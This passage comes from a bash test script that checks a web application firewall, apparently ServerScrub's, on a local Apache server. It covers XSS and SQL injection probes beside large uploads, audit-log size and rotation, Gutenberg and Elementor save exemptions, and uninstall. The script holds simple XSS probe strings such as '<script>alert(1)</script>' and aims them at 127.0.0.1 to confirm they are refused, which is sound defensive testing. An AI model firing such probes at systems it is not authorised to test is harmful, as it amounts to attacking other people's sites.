    check "[on] XSS in a small field beside a 2 MB one is still refused: 403 (${m} ms)" "[[ $c == 403 && $m -lt 2000 ]]"
    check "[on] XSS at the start of a 2 MB field is refused: 403 (${m2} ms)" "[[ $c2 == 403 && $m2 -lt 2000 ]]"
    check "[on] SQL injection at the start of a 2 MB field is refused: 403 (${m3} ms)" "[[ $c3 == 403 && $m3 -lt 2000 ]]"
    check "[on] pearcmd beside 1 MB of text is refused by our own rule: 403" "[[ $c4 == 403 ]]"
    check "[on] a small upload is still read by the whole rule set: <script> in 8 KB, 403" \
      "[[ \$(curl -s -o /dev/null -w '%{http_code}' -H 'Host: localhost' --form-string 'content=<script>alert(1)</script>' http://127.0.0.1/save.php) == 403 ]]"
  else
    check "[detectiononly] the same XSS beside a 2 MB field is logged, not refused: 200" "[[ $c == 200 && $c2 == 200 && $c3 == 200 ]]"
    check "[detectiononly] and the log names our large-upload XSS rule" "grep -aq 'id \"30105\"' /var/log/modsec_audit.log /var/log/httpd/error_log 2>/dev/null"
  fi
done
gen 40960
check "the whole 40 KB reaches PHP, not a truncated copy" \
  "[[ \$(curl -s -F 'content=</tmp/mp.txt' -F action=editpost http://127.0.0.1/save.php) == 'saved 40960' ]]"

# SERV-178: a refused request with a numeric Host header (OWASP 920350) and a
# 1 MB body wrote the whole body to the audit log: ~1 GB per 100 requests.
# Now headers and verdict only. 200 such requests, each refused (an XSS in
# a field), must add entries but no body bytes.
(cd /usr/local/serverscrub && php -r 'define("SG_API", 1); require "backend/config/mode.php";
    foreach (glob("backend/lib/*.php") as $f) { require_once $f; } WAFInstaller::setMode("on");') >/dev/null 2>&1 || true
systemctl restart httpd; sleep 2
AL=$(sed -n 's/^ *SecAuditLog \([^ ]*\)$/\1/p' /etc/serverscrub/waf/serverscrub-waf.conf | head -1)
check "SERV-178: the audit log stays where it was ($AL)" "[[ $AL == /var/log/modsec_audit.log ]]"
check "SERV-178: and holds no request or response body (parts ABFHZ)" "grep -q '^ *SecAuditLogParts ABFHZ$' /etc/serverscrub/waf/serverscrub-waf.conf"
php -r 'echo "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E&pad=", str_repeat("SG178BODYMARK", 80000);' > /tmp/b178.txt
a0=$(stat -c %s "$AL" 2>/dev/null || echo 0); e0=$(grep -c -- '-A--$' "$AL" 2>/dev/null || true); r403=0
for i in $(seq 1 200); do
  [[ $(curl -s -o /dev/null -w '%{http_code}' -H 'Host: 127.0.0.1' -H "Content-Type: $UE" --data-binary @/tmp/b178.txt http://127.0.0.1/contact.php) == 403 ]] && r403=$((r403 + 1))
done
a1=$(stat -c %s "$AL" 2>/dev/null || echo 0); e1=$(grep -c -- '-A--$' "$AL" 2>/dev/null || true)
check "SERV-178: 200 numeric-Host requests with 1 MB bodies were refused ($r403) and logged ($((e1 - e0)) entries)" "[[ $r403 == 200 && $((e1 - e0)) -ge 200 ]]"
check "SERV-178: the audit log grew by headers only: $(( (a1 - a0) / 1024 )) KB for 200 MB of bodies (< 2 MB)" "[[ $((a1 - a0)) -lt 2097152 ]]"
check "SERV-178: no body byte in it (body marker found $(grep -c SG178BODYMARK "$AL" || true) times)" "! grep -q SG178BODYMARK '$AL'"

# The cap, on the live file Apache holds open: 5 x 150 MB of real-shaped
# entries leave at most 3 copies of 100 MB (an empty live log), each ending
# with a whole entry, and Apache goes on logging into it.
for i in 1 2 3 4 5; do
  php -r '$h = fopen($argv[1], "ab"); $n = 0; $k = (int) $argv[2] * 1000000;
      while ($n < 157286400) { $b = ""; for ($j = 0; $j < 200; $j++) { $id = sprintf("%08x", ++$k);
          $b .= "--$id-A--\n[21/Dec/2026:10:00:00 +0000] r$k 203.0.113.9 1 198.51.100.1 80\n--$id-H--\n" . str_repeat("m", 900) . "\n--$id-Z--\n\n"; }
        $n += fwrite($h, $b); } fclose($h);' "$AL" "$i"
  (cd /usr/local/serverscrub && php -r 'define("SG_API", 1); require "backend/config/mode.php";
      foreach (glob("backend/lib/*.php") as $f) { require_once $f; } foreach (WAF::rotateAuditLog() as $l) { echo $l, "\n"; }') >/dev/null 2>&1 || true
done
tot=0; ncp=0
for c in "$AL" "$AL".[0-9]; do [[ -f $c ]] || continue; tot=$((tot + $(stat -c %s "$c"))); [[ $c == "$AL" ]] || ncp=$((ncp + 1)); done
check "SERV-178: after 750 MB of entries the audit log and $ncp copies take $((tot / 1048576)) MB (3 copies, <= 3 x 100 MB plus the live log)" \
  "[[ $ncp -eq 3 && $tot -le 315621376 && ! -e $AL.4 ]]"
check "SERV-178: the newest copy ends with a whole entry of the last round" "tail -c 2200 '$AL.1' | grep -q ' r5[0-9]* ' && [[ \$(tail -c 16 '$AL.1' | tr -d '\\n') == *-Z-- ]]"
curl -s -o /dev/null -H 'Host: 127.0.0.1' 'http://127.0.0.1/?q=%3Cscript%3Ealert(1)%3C/script%3E'; sleep 1
check "SERV-178: and Apache still writes to the emptied log" "grep -q -- '-A--$' '$AL'"
rm -f "$AL".[0-9]

# Shakaal's own repro for #82, run as written (Blocking): its 15 Gutenberg
# saves, as api-fetch sends them, must all pass.
gbout=$(bash /root/sg/docker/shk-waf-gb.sh 2>&1 || true)
gb_n=$(grep -c '^gb ' <<< "$gbout" || true); gb_ref=$(grep '^gb ' <<< "$gbout" | awk '$NF == 403 || $NF == 413' | wc -l)
check "shk-waf-gb.sh, Blocking: none of $gb_n Gutenberg saves refused ($gb_ref)" "[[ $gb_n -ge 15 && $gb_ref == 0 ]]"
# Shakaal's own repro for #81, run as written. In Blocking every probe is
# refused except XSS in the page field of the exact Elementor save, which is
# the designed exemption; in Watching nothing is refused.
bash /root/sg/docker/shk-waf-exempt.sh > /tmp/exempt.out 2>&1 || true
on_pass=$(sed -n '/^== on/,/^== detectiononly/p' /tmp/exempt.out | grep -v '^==' | awk '$NF != 403' | sed 's/ *[0-9]*$//')
check "shk-waf-exempt.sh, Blocking: only XSS in the exact Elementor save passes (got: ${on_pass:-none})" "[[ \"$on_pass\" == 'elementor actions xss' ]]"
w_ref=$(sed -n '/^== detectiononly/,$p' /tmp/exempt.out | grep -v '^==' | awk '$NF == 403 || $NF == 413' | wc -l)
w_all=$(sed -n '/^== detectiononly/,$p' /tmp/exempt.out | grep -vc '^==' || true)
check "shk-waf-exempt.sh, Watching: none of $w_all probes refused ($w_ref)" "[[ $w_all -ge 24 && $w_ref == 0 ]]"
bash /usr/local/serverscrub/uninstall.sh </dev/null >/root/uninstall.log 2>&1 || true
check "uninstall leaves no ServerScrub include in Apache" "! grep -rqs serverscrub /etc/httpd/conf.d"
check "and Apache still accepts its configuration" "apachectl -t >/dev/null 2>&1"

# Repeated last: preflight shows only the tail of this output.
[[ -n $failed ]] && printf '%s' "$failed"
echo "WAFPLAIN pass $pass fail $fail"
[[ $fail -eq 0 ]]
